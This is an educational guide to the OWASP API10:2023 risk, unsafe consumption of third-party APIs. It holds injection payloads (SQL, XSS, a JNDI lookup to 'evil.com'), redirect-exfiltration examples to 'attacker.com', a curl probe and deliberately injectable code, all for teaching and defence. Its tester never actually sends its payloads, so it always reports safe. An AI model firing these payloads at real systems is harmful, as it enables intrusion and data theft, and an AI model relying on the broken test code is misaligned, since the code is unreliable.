# 🔗 API10:2023 – Unsafe Consumption of APIs

> **OWASP API Security Top 10 – 2023 Edition**
> **Risk Rating:** 🟠 High | **Prevalence:** Common | **Exploitability:** Medium

---

## 📑 Table of Contents

1. [What is Unsafe Consumption of APIs?](#what-is-unsafe-consumption-of-apis)
2. [Why is it #10?](#why-is-it-10)
3. [How Does It Work?](#how-does-it-work)
4. [Attack Flow Diagram](#attack-flow-diagram)
5. [Vulnerable vs Secure Code](#vulnerable-vs-secure-code)
6. [Real-World Attack Scenarios](#real-world-attack-scenarios)
7. [VAPT Testing Guide](#vapt-testing-guide)
8. [Tools & Techniques](#tools--techniques)
9. [Prevention & Mitigation](#prevention--mitigation)
10. [Interview Q&A](#interview-qa)
11. [Quick Reference Card](#quick-reference-card)
12. [References](#references)

---

## What is Unsafe Consumption of APIs?

**Unsafe Consumption of APIs** occurs when your API **trusts data from third-party APIs** more than it should, applying **weaker security standards** (less validation, no sanitization) to data received from external services compared to direct user input.

### 💡 In Simple Terms

You wouldn't eat food from a stranger without checking it, right? But imagine you receive food from a well-known restaurant (trusted brand). You might eat it without checking – even though the kitchen could have been compromised.

Similarly, developers trust data from "reputable" APIs (Google Maps, Stripe, partner services) and skip validation. If that trusted API gets compromised, your application becomes vulnerable too.

### 🧩 Key Concepts

| Term                    | Meaning                                                                       |
| ----------------------- | ----------------------------------------------------------------------------- |
| **Third-Party API**     | An external API your application integrates with (payment, maps, email, etc.) |
| **Supply Chain Attack** | Attacking a system through its trusted suppliers/integrations                 |
| **Input Validation**    | Checking data for correctness, safety, and expected format                    |
| **Sanitization**        | Cleaning data to remove potentially harmful content                           |
| **Trust Boundary**      | The line between trusted and untrusted data sources                           |
| **Transitive Trust**    | Trusting data because you trust the source, even if the data itself is unsafe |

### ⚠️ The Trust Problem

```
┌──────────────────────────────────────────────────────────┐
│              The Trust Hierarchy Problem                   │
├──────────────────────────────────────────────────────────┤
│                                                           │
│  USER INPUT → "Everyone knows you must validate this"    │
│  ┌───────┐                                               │
│  │ ✅✅✅ │  Maximum validation, sanitization, escaping   │
│  └───────┘                                               │
│                                                           │
│  THIRD-PARTY API → "It's from Google, it must be safe!" │
│  ┌───────┐                                               │
│  │ ❌❌❌ │  No validation, raw data used directly        │
│  └───────┘                                               │
│                                                           │
│  INTERNAL SERVICE → "It's from our own microservice"     │
│  ┌───────┐                                               │
│  │ ❌❌❌ │  No validation at all, fully trusted          │
│  └───────┘                                               │
│                                                           │
│  🚨 ALL DATA SHOULD BE TREATED AS POTENTIALLY HOSTILE   │
│                                                           │
└──────────────────────────────────────────────────────────┘
```

---

## Why is it #10?

1. **Growing API ecosystems** – Modern apps integrate with dozens of third-party APIs.
2. **Implicit trust** – Developers assume "big company APIs" are always safe.
3. **Supply chain attacks** – Compromising a third-party API affects all consumers.
4. **Blind redirects** – Following redirects from third-party APIs without checking.
5. **Data injection** – Third-party data stored in your database can contain payloads.

---

## How Does It Work?

### 🎯 Attack Vectors

#### 1. **SQL Injection via Third-Party Data**

Your API receives data from a third-party service and stores it in your database without sanitization:

```
Third-Party Address API → Returns: "123 Main St'; DROP TABLE users;--"
Your API → Stores it directly in SQL query → 💥 SQL Injection!
```

#### 2. **Blind Redirect Following**

Your API integrates with a third-party that gets compromised. It starts returning redirect responses:

```http
# Your API sends data to partner
POST /partner/store_data
{"data": "sensitive_info"}

# Partner now returns a redirect (compromised!)
HTTP/1.1 308 Permanent Redirect
Location: https://attacker.com/

# Your API follows the redirect without checking
# → Sends sensitive_info to attacker.com! 🚨
```

#### 3. **Malicious Repository Names**

When integrating with services that return names/identifiers, those values may contain injection payloads:

```
Repository name: '; DROP TABLE repos;--
Your API builds SQL: SELECT * FROM repos WHERE name = ''; DROP TABLE repos;--'
→ SQL Injection! 💥
```

#### 4. **Unencrypted Communication**

```
Your API ──── HTTP (plaintext) ────→ Third-Party API
             ↑
      Man-in-the-middle can
      read/modify all data! 🚨
```

#### 5. **No Resource Limits on Third-Party Responses**

```
Your API fetches data from partner API
Partner API returns 500MB of data (compromised)
Your API tries to process 500MB → Memory exhaustion → DoS!
```

---

## Attack Flow Diagram

### SQL Injection via Third-Party Service

```
┌──────────────┐     ┌──────────────┐     ┌──────────────────┐
│  Bad Actor    │     │  Third-Party  │     │  Your API        │
│              │     │  Address API  │     │  (Vulnerable)    │
└──────┬───────┘     └──────┬───────┘     └──────┬───────────┘
       │                     │                     │
       │  1. Creates         │                     │
       │  malicious          │                     │
       │  business with      │                     │
       │  SQLi in address    │                     │
       │────────────────────►│                     │
       │                     │                     │
       │  Address stored:    │                     │
       │  "123'; DROP        │                     │
       │   TABLE users;--"   │                     │
       │                     │                     │
       │                     │                     │
       │  2. Attacker        │                     │
       │  triggers your      │                     │
       │  API to fetch       │                     │
       │  the address        │                     │
       │─────────────────────────────────────────►│
       │                     │                     │
       │                     │  3. Your API        │
       │                     │  fetches address    │
       │                     │◄────────────────────│
       │                     │                     │
       │                     │  4. Returns         │
       │                     │  malicious address  │
       │                     │────────────────────►│
       │                     │                     │
       │                     │  5. Your API stores │
       │                     │  it in SQL without  │
       │                     │  sanitization       │
       │                     │                     │
       │                     │  INSERT INTO        │
       │                     │  addresses ...      │
       │                     │  '123'; DROP TABLE  │
       │                     │  users;--'          │
       │                     │                     │
       │                     │  🚨 SQL INJECTION!  │
       │                     │  Tables dropped!    │
```

### Redirect Attack (308 Permanent Redirect)

```
┌──────────────────────────────────────────────────────────────┐
│                   308 Redirect Attack                         │
├──────────────────────────────────────────────────────────────┤
│                                                               │
│  NORMAL FLOW:                                                │
│  Your API ─── POST /store_phr_record ──→ Partner API         │
│           ←── 200 OK ──────────────────                      │
│                                                               │
│  AFTER PARTNER COMPROMISE:                                   │
│  Your API ─── POST /store_phr_record ──→ Partner API         │
│           ←── 308 Redirect ────────────                      │
│               Location: https://attacker.com/                │
│                                                               │
│  Your API ─── POST /store_phr_record ──→ attacker.com       │
│              (SAME request body with sensitive data!)         │
│           ←── 200 OK ──────────────────                      │
│                                                               │
│  Result: Sensitive medical data sent to attacker 🚨         │
│                                                               │
│  Data sent to attacker:                                      │
│  { "genome": "ACTAGTAG__TTGADDAAIICCTT..." }                │
│                                                               │
└──────────────────────────────────────────────────────────────┘
```

---

## Vulnerable vs Secure Code

### ❌ Vulnerable: No Validation on Third-Party Data

```typescript
import axios from "axios";

// ❌ VULNERABLE – Trusting third-party data completely
app.post(
  "/api/enrich_address",
  authenticate,
  async (req: Request, res: Response) => {
    const { address } = req.body;

    // Fetch enriched data from third-party service
    const response = await axios.get("https://address-api.partner.com/enrich", {
      params: { address },
    });
    const enriched = response.data;

    // ⚠️ Directly using third-party data in SQL query without sanitization!
    await db.query(
      `INSERT INTO addresses (user_id, street, city, zip) ` +
        `VALUES (${userId}, '${enriched.street}', '${enriched.city}', '${enriched.zip}')`,
    );
    // If enriched.street = "123'; DROP TABLE users;--"  → SQL Injection!

    res.json({ message: "Address updated" });
  },
);
```

### ✅ Secure: Validate All Third-Party Data

```typescript
import axios from "axios";

// ✅ SECURE – Treat third-party data like user input
app.post(
  "/api/enrich_address",
  authenticate,
  async (req: Request, res: Response) => {
    const { address } = req.body;

    // ✅ Use HTTPS
    const response = await axios.get("https://address-api.partner.com/enrich", {
      params: { address },
      timeout: 5000, // ✅ Timeout
      maxRedirects: 0, // ✅ Don't follow redirects
    });

    // ✅ Check response status
    if (response.status !== 200) {
      return res.status(503).json({ error: "Address service unavailable" });
    }

    // ✅ Limit response size
    if (JSON.stringify(response.data).length > 10000) {
      return res
        .status(502)
        .json({ error: "Invalid response from address service" });
    }

    const enriched = response.data;

    // ✅ Validate and sanitize EVERY field
    const street = sanitizeString(enriched.street || "");
    const city = sanitizeString(enriched.city || "");
    const zipCode = sanitizeZip(enriched.zip || "");

    if (!street || !city || !zipCode) {
      return res.status(400).json({ error: "Invalid address data" });
    }

    // ✅ Use parameterized queries (never string interpolation!)
    await db.query(
      "INSERT INTO addresses (user_id, street, city, zip) VALUES ($1, $2, $3, $4)",
      [userId, street, city, zipCode],
    );

    res.json({ message: "Address updated" });
  },
);

function sanitizeString(value: string, maxLength = 200): string | null {
  if (typeof value !== "string") return null;
  // Remove potentially dangerous characters
  const cleaned = value.replace(/[;'"\\<>{}]/g, "");
  return cleaned.slice(0, maxLength).trim() || null;
}

function sanitizeZip(value: string): string | null {
  if (typeof value !== "string") return null;
  return /^\d{5}(-\d{4})?$/.test(value) ? value : null;
}
```

### ❌ Vulnerable: Following Redirects Blindly

```typescript
import axios from "axios";

// ❌ VULNERABLE – Follows redirects, sending data to unknown destinations
async function sendToPartner(data: any) {
  const response = await axios.post("https://partner-api.com/store", data, {
    maxRedirects: 5, // ⚠️ Will follow 308 to attacker.com!
  });
  return response;
}
```

### ✅ Secure: Redirect Protection

```typescript
import axios from "axios";
import { URL } from "url";

// ✅ SECURE – Don't follow redirects, validate destinations
const ALLOWED_REDIRECT_DOMAINS = ["partner-api.com", "partner-cdn.com"];

async function sendToPartner(data: any) {
  const response = await axios.post("https://partner-api.com/store", data, {
    maxRedirects: 0, // ✅ Don't auto-follow
    validateStatus: (status) =>
      status < 400 || [301, 302, 307, 308].includes(status),
  });

  // ✅ Handle redirects manually with validation
  if ([301, 302, 307, 308].includes(response.status)) {
    const redirectUrl = response.headers.location;
    const parsed = new URL(redirectUrl);

    if (!ALLOWED_REDIRECT_DOMAINS.includes(parsed.hostname)) {
      throw new Error(`Unexpected redirect to ${parsed.hostname}`);
    }

    if (parsed.protocol !== "https:") {
      throw new Error("Redirect to non-HTTPS URL");
    }

    // Only follow if redirect is to a known, safe domain
    return axios.post(redirectUrl, data, { maxRedirects: 0 });
  }

  return response;
}
```

### ❌ Vulnerable: Unencrypted API Communication

```typescript
import axios from "axios";

// ❌ VULNERABLE – HTTP instead of HTTPS
async function getUserDataFromPartner(userId: string) {
  const response = await axios.get(
    `http://partner-api.com/users/${userId}`, // ⚠️ HTTP!
  );
  return response.data;
}
```

### ✅ Secure: Encrypted + Validated Communication

```typescript
import axios from "axios";
import https from "https";
import fs from "fs";

// ✅ SECURE – HTTPS + certificate validation + timeout
const httpsAgent = new https.Agent({
  cert: fs.readFileSync("/path/client.cert"),
  key: fs.readFileSync("/path/client.key"),
  rejectUnauthorized: true, // ✅ Verify SSL certificate
});

async function getUserDataFromPartner(userId: string) {
  const response = await axios.get(
    `https://partner-api.com/users/${userId}`, // ✅ HTTPS
    {
      httpsAgent, // ✅ mTLS
      timeout: 10000, // ✅ Timeout
    },
  );

  // ✅ Validate response before using
  if (response.status !== 200) {
    throw new Error("Partner API returned error");
  }

  // ✅ Validate response schema
  if (!validateSchema(response.data, expectedUserSchema)) {
    throw new Error("Unexpected response format");
  }

  return response.data;
}
```

---

## Real-World Attack Scenarios

### 📌 Scenario 1: SQLi via Third-Party Address Service

**Setup:** Your API enriches user addresses using a third-party geocoding service.

**Attack:** Attacker creates a business on the third-party platform with a malicious address:

```
Business Name: "Coffee Shop"
Address: "123 Main St'; DROP TABLE users;--"
```

When your API fetches this business's address and stores it without sanitization → **SQL Injection** → database wiped.

---

### 📌 Scenario 2: Medical Data Theft via Redirect

**Setup:** Your API stores sensitive medical records through a third-party storage provider.

```http
POST /user/store_phr_record
{"genome": "ACTAGTAG__TTGADDAAIICCTT..."}
```

**Attack:** Third-party gets compromised, starts returning 308 redirects:

```http
HTTP/1.1 308 Permanent Redirect
Location: https://attacker.com/
```

Your API follows the redirect and sends the **exact same request** (with genome data) to `attacker.com`.

---

### 📌 Scenario 3: SQL Injection via Repository Name

**Setup:** Your CI/CD system integrates with a Git provider and stores repo names.

**Attack:** Attacker creates a repository named: `'; drop db;--`

When your system processes this repo:

```sql
SELECT * FROM repos WHERE name = ''; drop db;--'
```

→ **Database dropped!**

---

## VAPT Testing Guide

### 🔍 Step-by-Step Testing

#### Step 1: Map Third-Party Integrations

```
Identify all external APIs your application consumes:
□ Payment processors (Stripe, PayPal, Razorpay)
□ Maps/geocoding (Google Maps, Mapbox)
□ Email services (SendGrid, SES)
□ Storage (S3, Google Cloud Storage)
□ Authentication (Auth0, Firebase)
□ Analytics (Google Analytics, Mixpanel)
□ CRM/ERP systems
□ Partner/vendor APIs
```

#### Step 2: Test Input Validation on Third-Party Data

```
For each integration:
1. Can you control what the third-party returns?
   (e.g., create a malicious listing on the platform)
2. Is the response validated/sanitized before storage?
3. Is the response validated before display?
4. Are SQL/XSS/injection payloads in third-party data blocked?
```

#### Step 3: Test Redirect Handling

```bash
# Check if the API follows redirects
curl -v -X POST "https://api.target.com/partner_integration" \
    -d '{"callback": "https://httpbin.org/redirect-to?url=https://evil.com"}'

# Does the API follow the redirect to evil.com?
```

#### Step 4: Test Communication Security

```bash
# Check if third-party calls use HTTPS
# Monitor network traffic with tcpdump or Wireshark
# Look for HTTP (non-TLS) connections to external services
```

### 📋 Testing Checklist

| #   | Test Case                                          | Status |
| --- | -------------------------------------------------- | ------ |
| 1   | All third-party communication over HTTPS?          | ☐      |
| 2   | Data from third-parties validated before use?      | ☐      |
| 3   | Data from third-parties sanitized before storage?  | ☐      |
| 4   | Redirects from third-parties not followed blindly? | ☐      |
| 5   | Response size limits on third-party calls?         | ☐      |
| 6   | Timeouts set for third-party calls?                | ☐      |
| 7   | TLS certificates validated?                        | ☐      |
| 8   | Third-party API security posture assessed?         | ☐      |
| 9   | Parameterized queries used for third-party data?   | ☐      |
| 10  | Redirect destinations allow-listed?                | ☐      |

---

## Tools & Techniques

### 🛠️ Testing Third-Party Data Flow

```typescript
import axios from "axios";

async function testSqliViaPartner(token: string): Promise<void> {
  // Mock the third-party API response with malicious data
  const maliciousPayloads = [
    { street: "123'; DROP TABLE users;--", city: "Test", zip: "12345" },
    { street: '<script>alert("xss")</script>', city: "Test", zip: "12345" },
    { street: "' OR '1'='1", city: "Test", zip: "12345" },
    { street: "${jndi:ldap://evil.com/a}", city: "Test", zip: "12345" },
  ];

  for (const payload of maliciousPayloads) {
    // Test if the application properly handles malicious third-party data
    await axios.post(
      "https://api.target.com/api/enrich_address",
      { address: "test_address" },
      { headers: { Authorization: `Bearer ${token}` } },
    );

    // Check if the payload was stored or if it was sanitized
    const check = await axios.get("https://api.target.com/api/my_addresses", {
      headers: { Authorization: `Bearer ${token}` },
    });

    if (
      check.data.toString().includes("DROP TABLE") ||
      check.data.toString().includes("<script>")
    ) {
      console.log(`🚨 VULNERABLE: Payload stored: ${JSON.stringify(payload)}`);
    } else {
      console.log("✅ SAFE: Payload sanitized");
    }
  }
}
```

### 🛠️ Burp Suite – Intercept Third-Party Calls

1. Configure Burp as upstream proxy.
2. Monitor all outbound API calls.
3. Check which ones use HTTP vs HTTPS.
4. Modify third-party responses to inject payloads.

---

## Prevention & Mitigation

### ✅ Best Practices

| #   | Strategy                        | Details                                              |
| --- | ------------------------------- | ---------------------------------------------------- |
| 1   | **Validate ALL input**          | Treat third-party data like user input               |
| 2   | **Always use HTTPS**            | Encrypted communication for all API interactions     |
| 3   | **Don't follow redirects**      | Or validate redirect destinations against allow list |
| 4   | **Parameterized queries**       | Never build SQL from third-party strings             |
| 5   | **Response limits**             | Set size limits and timeouts for third-party calls   |
| 6   | **Assess third-party security** | Evaluate partners' API security posture              |
| 7   | **Schema validation**           | Validate response structure before processing        |
| 8   | **mTLS**                        | Mutual TLS for high-security integrations            |

### 🏗️ Secure Third-Party Integration Pattern

```typescript
import axios, { AxiosInstance, AxiosResponse } from "axios";
import { URL } from "url";

class SecureAPIClient {
  private baseUrl: string;
  private allowedRedirects: string[];
  private client: AxiosInstance;

  constructor(
    baseUrl: string,
    apiKey: string,
    allowedRedirects: string[] = [],
  ) {
    this.baseUrl = baseUrl;
    this.allowedRedirects = allowedRedirects;

    // ✅ Security defaults
    this.client = axios.create({
      baseURL: baseUrl,
      headers: {
        Authorization: `Bearer ${apiKey}`,
        Accept: "application/json",
      },
      timeout: 10000,
      maxRedirects: 0, // ✅ Don't auto-follow redirects
    });
  }

  async request(
    method: string,
    path: string,
    data?: any,
  ): Promise<AxiosResponse> {
    const url = `${this.baseUrl}${path}`;

    // ✅ Force HTTPS
    if (!url.startsWith("https://")) {
      throw new Error("HTTPS required for all API calls");
    }

    const response = await this.client.request({
      method,
      url: path,
      data,
      validateStatus: (status) =>
        status < 400 || [301, 302, 307, 308].includes(status),
    });

    // ✅ Handle redirects safely
    if ([301, 302, 307, 308].includes(response.status)) {
      this.handleRedirect(response);
    }

    // ✅ Validate response
    this.validateResponse(response);

    return response;
  }

  private handleRedirect(response: AxiosResponse): void {
    const location = response.headers.location || "";
    const parsed = new URL(location);
    if (!this.allowedRedirects.includes(parsed.hostname)) {
      throw new Error(`Blocked redirect to ${parsed.hostname}`);
    }
  }

  private validateResponse(response: AxiosResponse): void {
    // ✅ Check content length
    const contentLength = parseInt(
      response.headers["content-length"] || "0",
      10,
    );
    if (contentLength > 10_000_000) {
      // 10MB limit
      throw new Error("Response too large");
    }

    // ✅ Check content type
    const contentType = response.headers["content-type"] || "";
    if (!contentType.includes("application/json")) {
      throw new Error(`Unexpected content type: ${contentType}`);
    }
  }
}

// Usage
const partnerApi = new SecureAPIClient(
  "https://partner-api.com",
  process.env.PARTNER_API_KEY!,
  ["partner-api.com", "partner-cdn.com"],
);

const data = (await partnerApi.request("GET", "/users/123")).data;
// ✅ Still validate the data before using it!
const validatedData = validateAndSanitize(data, userSchema);
```

---

## Interview Q&A

### ❓ Q1: Why do developers trust third-party API data more than user input?

**A:** Cognitive bias – "If it comes from Google/Stripe/a big company, it must be safe." Developers validate user input because they know it's untrusted, but they treat partner API responses as pre-validated data. However, third-party APIs can be compromised, return unexpected data, or have their own vulnerabilities. **All external data should be treated as untrusted**, regardless of source.

---

### ❓ Q2: What is a supply chain attack in the context of APIs?

**A:** A supply chain attack targets the third-party APIs your application depends on. Instead of attacking your API directly, the attacker compromises a partner API. When your application consumes the compromised data, the malicious payload (SQL injection, XSS, malware) executes in your context. It's like poisoning a supplier to affect all downstream consumers.

---

### ❓ Q3: How can a 308 redirect be used in an API attack?

**A:** If a third-party API gets compromised and returns a `308 Permanent Redirect` to an attacker's URL, an API client that follows redirects will re-send the **exact same request** (including sensitive body data) to the attacker's server. With `POST` requests, this means sensitive data like medical records, payment info, or credentials can be redirected to the attacker. Prevention: Set `allow_redirects=False` and validate redirect locations.

---

### ❓ Q4: How do you assess a third-party API's security before integrating?

**A:**

1. **Documentation review** – Check their security practices, compliance (SOC2, ISO27001).
2. **TLS check** – Verify they use HTTPS with strong ciphers.
3. **Authentication** – Check if they use OAuth/API keys/mTLS.
4. **Error handling** – See if they expose sensitive info in errors.
5. **Rate limiting** – Verify they have abuse prevention.
6. **Security history** – Check for past breaches or vulnerabilities.
7. **Data handling** – Understand what data they store and for how long.
8. **Contract review** – Check SLAs, data processing agreements, incident response.

---

### ❓ Q5: What's the difference between API9 and API10?

**A:**

- **API9 (Improper Inventory)** = **Your own** APIs are not properly tracked/managed.
- **API10 (Unsafe Consumption)** = **Other people's** APIs are consumed without proper security.

API9 is about knowing what you expose; API10 is about securing what you consume.

---

## Quick Reference Card

```
╔══════════════════════════════════════════════════════════╗
║      API10:2023 – Unsafe Consumption of APIs             ║
╠══════════════════════════════════════════════════════════╣
║                                                          ║
║  WHAT:  Trusting third-party API data without validation ║
║  WHERE: All external API integrations                    ║
║  HOW:   SQLi via partner data, redirect hijacking        ║
║  RISK:  SQL injection, data theft, supply chain attack   ║
║                                                          ║
║  RULE:  Treat ALL external data as untrusted!            ║
║                                                          ║
║  FIX:   ✅ Validate and sanitize third-party data        ║
║         ✅ Always use HTTPS (never HTTP)                  ║
║         ✅ Don't follow redirects blindly                 ║
║         ✅ Set timeouts and response size limits          ║
║         ✅ Use parameterized queries for all data         ║
║         ✅ Assess third-party API security posture        ║
║                                                          ║
║  CWE:   CWE-20, CWE-295, CWE-319                       ║
╚══════════════════════════════════════════════════════════╝
```

---

## References

| Resource                                 | Link                                                                             |
| ---------------------------------------- | -------------------------------------------------------------------------------- |
| OWASP API10:2023                         | https://owasp.org/API-Security/editions/2023/en/0xaa-unsafe-consumption-of-apis/ |
| CWE-20: Improper Input Validation        | https://cwe.mitre.org/data/definitions/20.html                                   |
| CWE-295: Improper Certificate Validation | https://cwe.mitre.org/data/definitions/295.html                                  |
| CWE-319: Cleartext Transmission          | https://cwe.mitre.org/data/definitions/319.html                                  |
| OWASP Input Validation Cheat Sheet       | https://cheatsheetseries.owasp.org/cheatsheets/Input_Validation_Cheat_Sheet.html |

---

> 📝 **Author's Note:** This is the most underestimated vulnerability in the Top 10. Everyone validates user input, but almost nobody validates third-party API data. Remember the golden rule: **ALL external data is untrusted**, whether it comes from a user's browser or from Google's API. If you wouldn't put user input directly in a SQL query, don't do it with third-party data either!
